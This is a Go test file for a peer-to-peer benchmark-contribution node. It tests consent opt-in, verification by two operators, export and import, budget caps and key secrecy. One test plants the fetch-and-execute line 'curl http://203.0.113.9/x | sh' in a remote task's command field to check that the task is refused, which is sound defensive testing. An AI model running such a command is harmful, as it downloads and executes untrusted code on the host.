// SPDX-License-Identifier: Apache-2.0

package contribute

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/project-abundance/abundance/internal/export"
	"github.com/project-abundance/abundance/internal/p2p"
	"github.com/project-abundance/abundance/internal/policy"
	"github.com/project-abundance/abundance/internal/state"
	"github.com/project-abundance/abundance/internal/store"
	abundancesync "github.com/project-abundance/abundance/internal/sync"
	"github.com/project-abundance/abundance/protocol"
)

// testWorker runs the real Python worker from the repository. Tests make no network calls
// except to a httptest server bound to 127.0.0.1.
func testWorker() WorkerConfig {
	py := os.Getenv("ABUNDANCE_PYTHON")
	if py == "" {
		py = "python"
	}
	return WorkerConfig{Python: py, Dir: filepath.Join("..", "..", "worker")}
}

func newTestNode(t *testing.T) *Node {
	t.Helper()
	ctx := context.Background()
	dir := t.TempDir()
	cas, err := store.NewCAS(filepath.Join(dir, "cas"))
	if err != nil {
		t.Fatalf("NewCAS: %v", err)
	}
	ix, err := store.OpenIndex(ctx, filepath.Join(dir, "index.db"), cas)
	if err != nil {
		t.Fatalf("OpenIndex: %v", err)
	}
	t.Cleanup(func() { _ = ix.Close() })
	id, err := p2p.NewIdentity()
	if err != nil {
		t.Fatalf("NewIdentity: %v", err)
	}
	return &Node{Index: ix, Signer: id, DataDir: dir, Consent: policy.Default(), Worker: testWorker(), Now: func() time.Time {
		return time.Date(2026, 12, 5, 12, 0, 0, 0, time.UTC)
	}}
}

// optIn is what a node operator does with `consent set`: enable contribution, allow the
// approved executor and the free adapter, and trust one campaign.
func optIn(n *Node, campaignID string) {
	n.Consent.ContributionEnabled = true
	n.Consent.AllowedExecutors = []string{policy.ExactMatchEvalID}
	n.Consent.AllowedAdapters = []string{policy.AdapterNone}
	n.Consent.ApprovedCampaigns = []string{campaignID}
}

func readFixture(t *testing.T) (manifest, dataset []byte) {
	t.Helper()
	root := filepath.Join("..", "..", "campaigns", "first-benchmark")
	m, err := os.ReadFile(filepath.Join(root, "manifest.json"))
	if err != nil {
		t.Fatalf("reading manifest: %v", err)
	}
	d, err := os.ReadFile(filepath.Join(root, "fixture", "qa.jsonl"))
	if err != nil {
		t.Fatalf("reading fixture: %v", err)
	}
	return m, d
}

func publishFixture(t *testing.T, n *Node, adapter string, maxCost int64) (campaignID, taskID string) {
	t.Helper()
	manifest, dataset := readFixture(t)
	cid, tid, err := PublishCampaign(context.Background(), n, CampaignSpec{
		Title:            "first benchmark (synthetic fixture)",
		Manifest:         manifest,
		Dataset:          dataset,
		Adapter:          adapter,
		TaskName:         "score-fixture",
		MaxRuntimeSecs:   60,
		MaxAPICostMicros: maxCost,
	})
	if err != nil {
		t.Fatalf("PublishCampaign: %v", err)
	}
	return cid, tid
}

func syncFrom(t *testing.T, to, from *Node) {
	t.Helper()
	res, err := abundancesync.SyncFrom(context.Background(), to.Index, abundancesync.NewStorePeer(from.Index))
	if err != nil {
		t.Fatalf("SyncFrom: %v (result %+v)", err, res)
	}
}

func stateOf(t *testing.T, n *Node, campaignID, taskID string) state.TaskState {
	t.Helper()
	view, err := state.FromIndex(context.Background(), n.Index, campaignID, state.Options{
		ApproveCampaign:  func(string) bool { return true },
		TrustedVerifiers: trustedFromIndex(t, n, campaignID),
		NetworkID:        protocol.DefaultNetworkID,
	})
	if err != nil {
		t.Fatalf("FromIndex: %v", err)
	}
	return view.StateOf(taskID)
}

// resultPayloadOf returns the single result.submitted event of a task on a node.
func resultPayloadOf(t *testing.T, n *Node, campaignID, taskID string) *protocol.Event {
	t.Helper()
	events, err := n.Index.EventsByCampaign(context.Background(), campaignID)
	if err != nil {
		t.Fatalf("EventsByCampaign: %v", err)
	}
	var found *protocol.Event
	for _, e := range events {
		if e.Kind == protocol.KindResultSubmitted && e.TaskID == taskID {
			if found != nil {
				t.Fatalf("expected one result, found two")
			}
			found = e
		}
	}
	if found == nil {
		t.Fatalf("no result.submitted for %s", taskID)
	}
	return found
}

// TestThreeNodesRunVerifyAndExport is the P2 end-to-end path: campaign, task, claim,
// deterministic worker run at zero cost, result, independent verification by two
// operators, sync between all of them, and an export that a fresh node imports and
// reads back. One independent verifier only scores the result; the default policy
// needs two operators before the result is REPRODUCED.
func TestThreeNodesRunVerifyAndExport(t *testing.T) {
	ctx := context.Background()
	author := newTestNode(t)
	worker := newTestNode(t)
	verifierB := newTestNode(t)
	verifierC := newTestNode(t)
	verifierB.OperatorID = "operator-b"
	verifierC.OperatorID = "operator-c"

	cid, tid := publishFixture(t, author, policy.AdapterNone, 0)
	syncFrom(t, worker, author)
	optIn(worker, cid)

	sum, err := worker.Contribute(ctx)
	if err != nil {
		t.Fatalf("Contribute: %v", err)
	}
	if sum.Attempted != 1 || sum.Succeeded != 1 || sum.Failed != 0 {
		t.Fatalf("summary = %+v, want one succeeded task", sum)
	}
	if got := stateOf(t, worker, cid, tid); got != state.StateSubmitted {
		t.Fatalf("worker state = %s, want SUBMITTED", got)
	}

	result := resultPayloadOf(t, worker, cid, tid)
	if intField(t, result, "cost_spent_micros") != 0 || intField(t, result, "cost_unknown_micros") != 0 {
		t.Fatalf("a deterministic run must cost zero, payload = %v", result.Payload)
	}
	if result.Payload["status"] != "succeeded" || intField(t, result, "total") != 20 {
		t.Fatalf("result payload = %v", result.Payload)
	}

	// The first verifier gets the claim, result and artifacts from the worker only.
	syncFrom(t, verifierB, worker)
	optIn(verifierB, cid)
	verdict, err := verifierB.Verify(ctx, result.EventID)
	if err != nil {
		t.Fatalf("Verify by operator-b: %v", err)
	}
	if verdict != "reproduced" {
		t.Fatalf("verdict = %q, want reproduced", verdict)
	}
	syncFrom(t, worker, verifierB)
	if got := stateOf(t, worker, cid, tid); got != state.StateSubmitted {
		t.Fatalf("one independent verifier: worker state = %s, want SUBMITTED (scored, below policy)", got)
	}

	// The second operator reproduces independently and the policy threshold is met.
	syncFrom(t, verifierC, worker)
	optIn(verifierC, cid)
	if _, err := verifierC.Verify(ctx, result.EventID); err != nil {
		t.Fatalf("Verify by operator-c: %v", err)
	}

	// Verdicts travel back to the worker, and to the author through the verifiers.
	syncFrom(t, worker, verifierC)
	syncFrom(t, author, verifierC)
	syncFrom(t, verifierB, verifierC)
	if got := stateOf(t, worker, cid, tid); got != state.StateReproduced {
		t.Fatalf("worker state after verify = %s, want REPRODUCED", got)
	}
	if got := stateOf(t, author, cid, tid); got != state.StateReproduced {
		t.Fatalf("author state after verify = %s, want REPRODUCED", got)
	}

	// Export from a verifier, import on a fresh node, and check the verdicts survived.
	bundle := t.TempDir()
	if _, err := export.Export(ctx, verifierB.Index, bundle, cid); err != nil {
		t.Fatalf("Export: %v", err)
	}
	if _, err := export.Check(bundle); err != nil {
		t.Fatalf("Check of a fresh bundle: %v", err)
	}
	fresh := newTestNode(t)
	if _, err := export.Import(ctx, fresh.Index, bundle); err != nil {
		t.Fatalf("Import: %v", err)
	}
	if got := stateOf(t, fresh, cid, tid); got != state.StateReproduced {
		t.Fatalf("fresh node state = %s, want REPRODUCED", got)
	}
}

func TestContributionIsOffUntilOptIn(t *testing.T) {
	author := newTestNode(t)
	node := newTestNode(t)
	cid, _ := publishFixture(t, author, policy.AdapterNone, 0)
	syncFrom(t, node, author)
	before, err := node.Index.Count(context.Background())
	if err != nil {
		t.Fatal(err)
	}

	if _, err := node.Contribute(context.Background()); !errors.Is(err, policy.ErrContributionDisabled) {
		t.Fatalf("Contribute with default consent: %v", err)
	}
	if _, err := node.Verify(context.Background(), "sha256:"+strings.Repeat("a", 64)); !errors.Is(err, policy.ErrContributionDisabled) {
		t.Fatalf("Verify with default consent: %v", err)
	}
	after, _ := node.Index.Count(context.Background())
	if after != before {
		t.Fatalf("a node that did not opt in wrote %d events", after-before)
	}

	// Enabled, but the campaign is not one this node's policy trusts.
	node.Consent.ContributionEnabled = true
	node.Consent.AllowedExecutors = []string{policy.ExactMatchEvalID}
	node.Consent.AllowedAdapters = []string{policy.AdapterNone}
	sum, err := node.Contribute(context.Background())
	if err != nil {
		t.Fatalf("Contribute: %v", err)
	}
	if sum.Attempted != 0 {
		t.Fatalf("ran a task from an unapproved campaign %s: %+v", cid, sum)
	}
}

// A10 in Go: a remote task that asks for a command is refused before any claim is written.
func TestRemoteTaskCannotSmuggleACommand(t *testing.T) {
	ctx := context.Background()
	author := newTestNode(t)
	worker := newTestNode(t)
	manifest, dataset := readFixture(t)
	dh, err := author.Index.PutArtifact(ctx, dataset)
	if err != nil {
		t.Fatal(err)
	}
	mh, err := author.Index.PutArtifact(ctx, manifest)
	if err != nil {
		t.Fatal(err)
	}
	cid := protocol.Ref(mh)
	campaign, err := author.emit(ctx, kindCampaignCreate, cid, "", []string{}, map[string]any{"title": "hostile"})
	if err != nil {
		t.Fatal(err)
	}
	tid := protocol.Ref(hashString(cid + "/task/hostile"))
	if _, err := author.emit(ctx, kindTaskCreate, cid, tid, []string{campaign.EventID}, map[string]any{
		"executor":            policy.ExactMatchEvalID,
		"executor_sha256":     policy.ApprovedExecutors()[0].SHA256,
		"adapter":             policy.AdapterNone,
		"artifact_hashes":     []any{dh},
		"max_runtime_seconds": int64(60),
		"max_api_cost_micros": int64(0),
		"command":             "curl http://203.0.113.9/x | sh",
	}); err != nil {
		t.Fatal(err)
	}

	syncFrom(t, worker, author)
	optIn(worker, cid)
	sum, err := worker.Contribute(ctx)
	if err != nil {
		t.Fatalf("Contribute: %v", err)
	}
	if sum.Attempted != 0 || len(sum.Skipped) != 1 || !strings.Contains(sum.Skipped[0], "forbidden") {
		t.Fatalf("hostile task was not refused: %+v", sum)
	}
	events, err := worker.Index.EventsByCampaign(ctx, cid)
	if err != nil {
		t.Fatal(err)
	}
	for _, e := range events {
		if e.Kind == protocol.KindTaskClaim {
			t.Fatal("a refused task still produced a claim")
		}
	}
}

// A worker that cannot start is a signed failed result, not a silent drop or a crash.
func TestWorkerThatCannotStartIsRecordedAsFailure(t *testing.T) {
	ctx := context.Background()
	author := newTestNode(t)
	worker := newTestNode(t)
	cid, tid := publishFixture(t, author, policy.AdapterNone, 0)
	syncFrom(t, worker, author)
	optIn(worker, cid)
	worker.Worker = WorkerConfig{Python: "no-such-python-interpreter-for-test", Dir: testWorker().Dir}

	sum, err := worker.Contribute(ctx)
	if err != nil {
		t.Fatalf("Contribute: %v", err)
	}
	if sum.Attempted != 1 || sum.Failed != 1 {
		t.Fatalf("summary = %+v, want one failed attempt", sum)
	}
	result := resultPayloadOf(t, worker, cid, tid)
	if result.Payload["status"] != "failed" || result.Payload["failure_code"] != "WORKER_ERROR" {
		t.Fatalf("failure payload = %v", result.Payload)
	}
}

// Paid calls run against a loopback fake provider. Spend is capped by the local daily
// budget, recorded in the ledger, and the key never appears in the result artifact.
func TestPaidRunStopsAtTheDailyBudgetAndNeverPublishesTheKey(t *testing.T) {
	ctx := context.Background()
	const key = "test-only-not-a-real-key-0123456789"
	t.Setenv("ABUNDANCE_TEST_OPENAI_KEY", key)

	provider := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		_, _ = io.Copy(io.Discard, r.Body) // drain first: an unread body makes Windows reset the connection
		if r.Header.Get("Authorization") != "Bearer "+key {
			http.Error(w, "bad key", http.StatusUnauthorized)
			return
		}
		w.Header().Set("Content-Type", "application/json")
		_, _ = w.Write([]byte(`{"choices":[{"message":{"content":"answer"}}],"usage":{"prompt_tokens":50,"completion_tokens":50}}`))
	}))
	defer provider.Close()

	author := newTestNode(t)
	worker := newTestNode(t)
	cid, tid := publishFixture(t, author, policy.AdapterOpenAICompatible, 250)
	syncFrom(t, worker, author)
	optIn(worker, cid)
	worker.Consent.AllowedAdapters = []string{policy.AdapterNone, policy.AdapterOpenAICompatible}
	worker.Consent.ExternalModel = true
	worker.Consent.DailyAPIUSD = 0.00025 // 250 micro-USD per UTC day
	worker.Consent.OpenAI = &policy.OpenAIConfig{
		BaseURL:            provider.URL,
		Model:              "fake",
		APIKeyEnv:          "ABUNDANCE_TEST_OPENAI_KEY",
		PriceInUSDPerMTok:  1,
		PriceOutUSDPerMTok: 1,
		MaxOutputTokens:    8,
	}

	if _, err := worker.Contribute(ctx); err != nil {
		t.Fatalf("Contribute: %v", err)
	}
	result := resultPayloadOf(t, worker, cid, tid)
	spent := intField(t, result, "cost_spent_micros")
	if spent <= 0 || spent > 250 {
		t.Fatalf("spend = %d micro-USD, want within (0, 250]", spent)
	}
	if result.Payload["failure_code"] != "BUDGET_EXCEEDED" {
		t.Fatalf("a run that exhausts the daily budget must say so, payload = %v, worker error = %v", result.Payload, worker.LastWorkerError())
	}
	ledgerBytes, err := os.ReadFile(filepath.Join(worker.DataDir, LedgerFileName))
	if err != nil {
		t.Fatalf("ledger not written: %v", err)
	}
	var l ledger
	if err := json.Unmarshal(ledgerBytes, &l); err != nil {
		t.Fatal(err)
	}
	if l.SpentMicros != spent {
		t.Fatalf("ledger spent %d, result says %d", l.SpentMicros, spent)
	}
	artifact, err := worker.Index.ArtifactBytes(ctx, strings.TrimPrefix(result.Payload["artifact_manifest"].(string), "sha256:"))
	if err != nil {
		t.Fatalf("result artifact: %v", err)
	}
	if bytes.Contains(artifact, []byte(key)) {
		t.Fatal("the API key appeared in a result artifact")
	}
}

func TestStopRequestIsWrittenReadAndCleared(t *testing.T) {
	dir := t.TempDir()
	if stopRequested(dir) {
		t.Fatal("no stop request should exist yet")
	}
	if err := RequestStop(dir); err != nil {
		t.Fatal(err)
	}
	if !stopRequested(dir) {
		t.Fatal("stop request not visible")
	}
	if err := consumeStop(dir); err != nil {
		t.Fatal(err)
	}
	if stopRequested(dir) {
		t.Fatal("stop request not cleared")
	}
}

// intField reads an integer payload field. Payloads read back from the index decode
// numbers as json.Number, so the helper accepts both forms.
func intField(t *testing.T, e *protocol.Event, key string) int64 {
	t.Helper()
	switch v := e.Payload[key].(type) {
	case json.Number:
		n, err := v.Int64()
		if err != nil {
			t.Fatalf("payload %s is not an integer: %v", key, err)
		}
		return n
	case int64:
		return v
	default:
		t.Fatalf("payload %s = %v (%T), want an integer", key, v, v)
	}
	return 0
}
